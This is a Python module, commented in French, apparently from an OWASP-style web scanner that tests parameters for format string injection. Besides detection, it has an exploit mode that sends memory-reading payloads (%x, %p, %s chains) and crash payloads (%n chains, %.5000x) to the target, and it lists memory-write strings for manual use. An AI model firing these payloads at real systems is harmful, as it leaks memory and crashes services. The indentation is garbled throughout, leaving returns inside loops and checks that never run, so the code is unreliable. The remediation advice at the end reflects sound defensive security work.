# modules/inpv/inpv_13.py
"""
WSTG-INPV-13: Testing for Format String Injection
OWASP Web Security Testing Guide v4.2
Version: Production 1.0
"""

import re
from typing import List, Dict, Optional
import urllib.parse

from modules.base import BaseModule, Vulnerability, Severity
from utils.payload_loader import load_payloads
from core.exceptions import ModuleExecutionError

class WSTG_INPV_13(BaseModule):
    """
    Module de test pour les injections de format string
    Détecte les vulnérabilités dans les fonctions printf/sprintf
    """

    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "Format String Injection"
        self.wstg_id = "WSTG-INPV-13"
        self.description = "Test for format string injection vulnerabilities"

        # Payloads
        self.payloads = load_payloads('format_string.txt')

        # Spécificateurs de format
        self.format_specifiers = [
        '%s', '%x', '%d', '%c', '%p', '%n', '%hn',
        '%hhn', '%.20d', '%08x', '%*.*d', '%1$s', '%2$x'
        ]

        # Signatures de vulnérabilité
        self.vuln_signatures = [
        '41414141', # AAAA en hex
        '0x41414141',
        'Segmentation fault',
        'Access violation',
        'stack smashing',
        'buffer overflow',
        'illegal instruction',
        'memory dump',
        'stack trace',
        'core dumped'
        ]

    async def scan(self) -> List[Vulnerability]:
        """
        Mode scan - Détection des injections format string
        """
        self.logger.info(f" Scan Format String Injection sur {self.target}")

        try:
            # 1. Trouver les points d'entrée
            entry_points = await self._find_entry_points()
            self.logger.info(f" {len(entry_points)} points d'entrée")

            # 2. Tester avec des format strings
            for point in entry_points:
                await self._test_format_string(point)

            return self.vulnerabilities

        except Exception as e:
            self.logger.error(f"Erreur lors du scan: {e}")
            raise ModuleExecutionError(self.wstg_id, str(e))

    async def exploit(self) -> List[Vulnerability]:
        """
        Mode exploitation - Lecture mémoire et crash
        """
        self.logger.info(f" Exploitation Format String sur {self.target}")

        confirmed = []

        for vuln in self.vulnerabilities:
            # Tenter de lire la mémoire
            memory_data = await self._read_memory(vuln)

            # Tenter de causer un crash
            crashed = await self._attempt_crash(vuln)

            if memory_data or crashed:
                vuln.confirmed = True
                vuln.severity = Severity.HIGH
                vuln.cvss = 8.0
                vuln.memory_data = memory_data
                vuln.crashed = crashed
                vuln.manual_check = self._get_manual_verification(vuln)
                confirmed.append(vuln)

                return confirmed

    async def _find_entry_points(self) -> List[Dict]:
        """
        Trouve les points d'entrée
        """
        entry_points = []

        # URLs avec paramètres
        if '?' in self.target:
            base, query = self.target.split('?', 1)
            params = query.split('&')

            for param in params:
                if '=' in param:
                    name, value = param.split('=', 1)
                    entry_points.append({
                    'url': base,
                    'method': 'GET',
                    'parameter': name,
                    'original_value': value,
                    'type': 'url'
                    })

                    # Crawler pour trouver d'autres paramètres
                    try:
                        response, status, headers = await self.http.get(self.target)
                        forms = self._extract_forms(response)

                        for form in forms:
                            for field in form['fields']:
                                entry_points.append({
                                'url': form['action'],
                                'method': form['method'],
                                'parameter': field['name'],
                                'type': 'form',
                                'form_data': form
                                })

                    except Exception as e:
                        self.logger.debug(f"Erreur crawling: {e}")

                        return entry_points

        return entry_points
    async def _test_format_string(self, point: Dict):
        """
        Teste un point avec des format strings
        """
        url = point['url']
        param = point['parameter']
        method = point.get('method', 'GET')

        # Payload avec AAAA pour identifier les réflexions
        test_payload = "AAAA" + "%x" * 20 # 20 spécificateurs

        try:
            encoded = urllib.parse.quote(test_payload)

            if method.upper() == 'GET':
                test_url = f"{url}?{param}={encoded}"
                response, status, headers = await self.http.get(test_url)
            else:
                data = {param: test_payload}
                response, status, headers = await self.http.post(url, data=data)

                # Vérifier les signes de vulnérabilité
                if self._is_vulnerable(response):
                    vuln = Vulnerability(
                    id=f"{self.wstg_id}-{len(self.vulnerabilities)+1}",
                    name="Format String Injection",
                    description=f"Parameter '{param}' is vulnerable to format string injection",
                    severity=Severity.HIGH,
                    cvss=7.5,
                    url=url,
                    parameter=param,
                    method=method,
                    evidence=self._extract_evidence(response),
                    solution=self._get_solution(),
                    references=[
                    "https://owasp.org/www-community/attacks/Format_string_attack",
                    "https://portswigger.net/web-security/format-string"
                    ]
                    )
                    self.vulnerabilities.append(vuln)

        except Exception as e:
            self.logger.debug(f"Erreur test format string: {e}")

    def _is_vulnerable(self, response: str) -> bool:
        """
        Vérifie si la réponse indique une vulnérabilité
        """
        # Chercher des adresses mémoire (0x...)
        hex_pattern = r'0x[0-9a-fA-F]{8}'
        if re.search(hex_pattern, response):
            return True

            # Chercher des séquences de AAAA (41414141)
            for sig in self.vuln_signatures:
                if sig in response:
                    return True

                    # Chercher des piles d'appels
                    stack_patterns = [
                    'at ', ' in ', 'line ', 'Stack trace',
                    'Exception in thread', 'error', 'warning'
                    ]

                    stack_count = 0
                    for pattern in stack_patterns:
                        if pattern in response.lower():
                            stack_count += 1

                            return stack_count >= 2

    async def _read_memory(self, vuln: Vulnerability) -> Optional[str]:
        """
        Tente de lire la mémoire avec des format strings
        """
        url = vuln.url
        param = vuln.parameter
        method = vuln.method

        # Différents payloads pour lire la mémoire
        payloads = [
        "%x %x %x %x %x %x %x %x %x %x",
        "%p %p %p %p %p %p %p %p %p %p",
        "%d %d %d %d %d %d %d %d %d %d",
        "%s %s %s %s %s %s %s %s %s %s"
        ]

        results = []

        for payload in payloads:
            try:
                encoded = urllib.parse.quote(payload)

                if method.upper() == 'GET':
                    test_url = f"{url}?{param}={encoded}"
                    response, status, headers = await self.http.get(test_url)
                else:
                    response, status, headers = await self.http.post(url, data={param: payload})

                    # Extraire les valeurs hexadécimales
                    hex_values = re.findall(r'(?:0x)?[0-9a-fA-F]{8}', response)
                    if hex_values:
                        results.extend(hex_values[:10])

            except Exception as e:
                continue

            return ', '.join(results) if results else None

    async def _attempt_crash(self, vuln: Vulnerability) -> bool:
        """
        Tente de crasher l'application
        """
        url = vuln.url
        param = vuln.parameter
        method = vuln.method

        # Payloads qui peuvent causer un crash
        crash_payloads = [
        "%n%n%n%n%n%n%n%n%n%n",
        "%s%s%s%s%s%s%s%s%s%s",
        "%.5000x" * 10,
        "%*.*d" * 20
        ]

        for payload in crash_payloads:
            try:
                encoded = urllib.parse.quote(payload)

                if method.upper() == 'GET':
                    test_url = f"{url}?{param}={encoded}"
                    response, status, headers = await self.http.get(test_url)
                else:
                    response, status, headers = await self.http.post(url, data={param: payload})

                    # Si le status est 500 ou si la réponse est vide
                    if status >= 500 or len(response) < 100:
                        return True

            except Exception as e:
                # Exception = probablement crash
                return True

                return False

    def _extract_forms(self, html: str) -> List[Dict]:
        """
        Extrait les formulaires du HTML
        """
        import re
        forms = []

        form_pattern = r'<form.*?</form>'
        input_pattern = r'<input.*?>'

        for form_html in re.findall(form_pattern, html, re.DOTALL | re.IGNORECASE):
            method_match = re.search(r'method=["\'](.*?)["\']', form_html, re.IGNORECASE)
            action_match = re.search(r'action=["\'](.*?)["\']', form_html, re.IGNORECASE)

            fields = []
            for input_html in re.findall(input_pattern, form_html, re.IGNORECASE):
                name_match = re.search(r'name=["\'](.*?)["\']', input_html, re.IGNORECASE)
                type_match = re.search(r'type=["\'](.*?)["\']', input_html, re.IGNORECASE)

                if name_match:
                    fields.append({
                    'name': name_match.group(1),
                    'type': type_match.group(1) if type_match else 'text'
                    })

                    forms.append({
                    'action': action_match.group(1) if action_match else self.target,
                    'method': method_match.group(1).upper() if method_match else 'GET',
                    'fields': fields
                    })

                    return forms

    def _extract_evidence(self, response: str) -> str:
        """
        Extrait une preuve de la vulnérabilité
        """
        # Chercher des adresses mémoire
        hex_match = re.search(r'(0x[0-9a-fA-F]{8})', response)
        if hex_match:
            return f"Memory address leaked: {hex_match.group(1)}"

            # Chercher des erreurs
            for sig in self.vuln_signatures:
                if sig in response:
                    return f"Error signature: {sig}"

                    return response[:200]

    def _get_manual_verification(self, vuln: Vulnerability) -> Dict:
        """
        Génère les instructions de vérification manuelle
        """
        return {
        'title': f"Vérification manuelle Format String sur {vuln.parameter}",
        'steps': [
        f"1. Testez: {vuln.url}?{vuln.parameter}=AAAA%x.%x.%x.%x",
        "2. Si '41414141' ou des adresses hex apparaissent, vulnérable",
        "3. Essayez: %p.%p.%p.%p pour des adresses mémoire",
        "4. Testez: %s.%s.%s pour tenter de crasher",
        "5. Observez les erreurs 500 ou les stack traces"
        ],
        'payloads': """
        # Lecture de la pile
        %x.%x.%x.%x.%x.%x
        %p.%p.%p.%p.%p.%p
        %d.%d.%d.%d.%d.%d

        # Accès paramétré
        %1$p %2$p %3$p %4$p
        %1$x %2$x %3$x %4$x

        # Écriture mémoire (dangereux)
        %n (peut causer un crash)
        %.5000x%n (débordement)

        # Pour identifier le type
        AAAA%p BBBB%p CCCC%p
        """,
        'risk': "Lecture mémoire, crash applicatif, exécution de code",
        'impact': "Fuites d'informations sensibles, déni de service"
        }

    def _get_solution(self) -> str:
        """
        Retourne la solution pour corriger la vulnérabilité
        """
        return """
        Pour corriger les injections format string:

        1. Ne jamais utiliser d'entrées utilisateur directement dans des fonctions de format:
        - printf(user_input) → Dangereux
        - printf("%s", user_input) → Sûr

        2. Utiliser des fonctions avec format fixe:
        - puts() au lieu de printf()
        - write() au lieu de fprintf()
        - String concatenation plutôt que format

        3. Langages modernes:
        - Python: utiliser format() avec paramètres nommés
        - Java: utiliser MessageFormat avec validation
        - C#: utiliser StringBuilder ou interpolation

        4. Validation:
        - Limiter la longueur des entrées
        - Rejeter les caractères '%'
        - Échapper les '%' en '%%'

        5. Compilation sécurisée:
        - Activer les protections du compilateur
        - FORTIFY_SOURCE (gcc)
        - Canaries de pile
        """
